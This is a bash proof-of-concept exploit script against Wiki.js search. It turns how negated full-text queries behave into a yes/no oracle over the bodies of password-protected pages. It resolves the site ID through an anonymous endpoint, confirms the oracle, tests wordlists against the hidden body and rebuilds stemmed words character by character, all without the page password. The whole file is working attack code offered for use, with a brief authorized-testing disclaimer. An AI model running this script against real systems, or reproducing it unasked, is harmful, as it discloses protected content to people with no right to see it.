#!/usr/bin/env bash
#
# Wiki.js <= 3.11.0 - password-protected page body disclosure via search.
#
# The page search ANDs two full-text predicates. Only one was taught about the
# page password; the other matches the full body vector for every row. A
# negated term (`anchor -secret`) is false on that predicate exactly when the
# body contains the term, so the page's presence in the results becomes a
# yes/no oracle over its hidden body.
#
# This confirms the oracle and, optionally, harvests it: membership against a
# wordlist, or prefix reconstruction of an unknown body lexeme.
#
# Read-only, one request per probe, no password needed. Use it on systems you
# are allowed to test.
#
#   ./wikijs-search-password-oracle.sh -u http://127.0.0.1:3000 -t payroll -a Payroll
#   ./wikijs-search-password-oracle.sh -u ... -t payroll -a Payroll -w words.txt
#   ./wikijs-search-password-oracle.sh -u ... -t payroll -a Payroll -r -s zeb

set -euo pipefail

URL=http://127.0.0.1:3000
LOCALE=en
TARGET= ANCHOR= WORDLIST= CHARSET='abcdefghijklmnopqrstuvwxyz0123456789'
RECONSTRUCT=0 SEED= MAXLEN=24

usage() { sed -n '2,/^set -e/{/^set -e/!p}' "$0" | sed 's/^#\s\?//'; exit 1; }

while getopts 'u:t:a:w:l:c:rs:h' o; do
  case $o in
    u) URL=${OPTARG%/} ;;
    t) TARGET=$OPTARG ;;
    a) ANCHOR=$OPTARG ;;
    w) WORDLIST=$OPTARG ;;
    l) LOCALE=$OPTARG ;;
    c) CHARSET=$OPTARG ;;
    r) RECONSTRUCT=1 ;;
    s) RECONSTRUCT=1; SEED=$OPTARG ;;
    *) usage ;;
  esac
done
[[ -n $TARGET && -n $ANCHOR ]] || usage

host=$(printf '%s' "$URL" | sed -E 's#^https?://([^/:]+).*#\1#')

# The frontend resolves a site by hostname, and that endpoint is anonymous, so
# the UUID the search path wants is a single unauthenticated lookup away.
site=$(curl -fsS "$URL/_api/sites/$host" | grep -oE '"id":"[0-9a-f-]{36}"' | head -1 | cut -d'"' -f4)
[[ -n ${site:-} ]] || { echo "could not resolve siteId for host '$host'" >&2; exit 1; }

# urlencode a query term (space, and the few chars to_tsquery cares about).
enc() { printf '%s' "$1" | sed -e 's/ /%20/g' -e 's/*/%2A/g' -e 's/&/%26/g' -e 's/+/%2B/g'; }

# Does the target page appear for this query string?
hit() {
  curl -fsS "$URL/_api/sites/$site/pages/search?locale=$LOCALE&query=$(enc "$1")" \
    | grep -q "\"path\":\"$TARGET\""
}

# The oracle: the body contains TERM iff the page drops out of `anchor -term`.
present() { hit "$ANCHOR -$1" && return 1 || return 0; }

echo "[*] target http://$host  site $site  page /$TARGET  anchor '$ANCHOR'"

# Sanity: the anchor must surface the page, or every answer below is noise.
hit "$ANCHOR" || { echo "[!] anchor '$ANCHOR' does not return /$TARGET - pick a title/description word" >&2; exit 1; }
if ! hit "$ANCHOR -$ANCHOR"; then
  echo "[+] oracle live: '$ANCHOR -$ANCHOR' withholds the page (anchor is in the full vector)"
else
  echo "[!] oracle did not trigger - target may not be password-protected" >&2; exit 1
fi

if [[ -n $WORDLIST ]]; then
  echo "[*] membership over $WORDLIST:"
  while IFS= read -r w; do
    [[ -z $w || $w == \#* ]] && continue
    if present "$w"; then echo "    IN BODY   $w"; else echo "    -         $w"; fi
  done < "$WORDLIST"
fi

if [[ $RECONSTRUCT -eq 1 ]]; then
  # `-prefix*` withholds the page when a body word starts with that prefix. We
  # extend a seed as long as exactly one character keeps the prefix alive. When
  # several do, that is Postgres' stemmer collapsing them onto one lexeme (e.g.
  # `confe` and `confi` both reduce to `conf`), so we report the branch and stop
  # rather than invent letters. From the empty seed everything branches at once,
  # which is why a seed is worth giving.
  echo "[*] extending prefix '${SEED}*' (recovers the stemmed lexeme):"
  present "${SEED}*" || { echo "[!] no body word starts with '$SEED'"; exit 0; }
  prefix=$SEED
  while (( ${#prefix} < MAXLEN )); do
    branch=
    for (( i=0; i<${#CHARSET}; i++ )); do
      c=${CHARSET:i:1}
      present "${prefix}${c}*" && branch+=$c
    done
    case ${#branch} in
      0) break ;;
      1) prefix+=$branch; echo "    ${prefix}*" ;;
      *) echo "[=] '${prefix}*' confirmed; next char ambiguous after stemming: [$branch]"; exit 0 ;;
    esac
  done
  echo "[=] recovered stemmed lexeme: ${prefix}"
fi
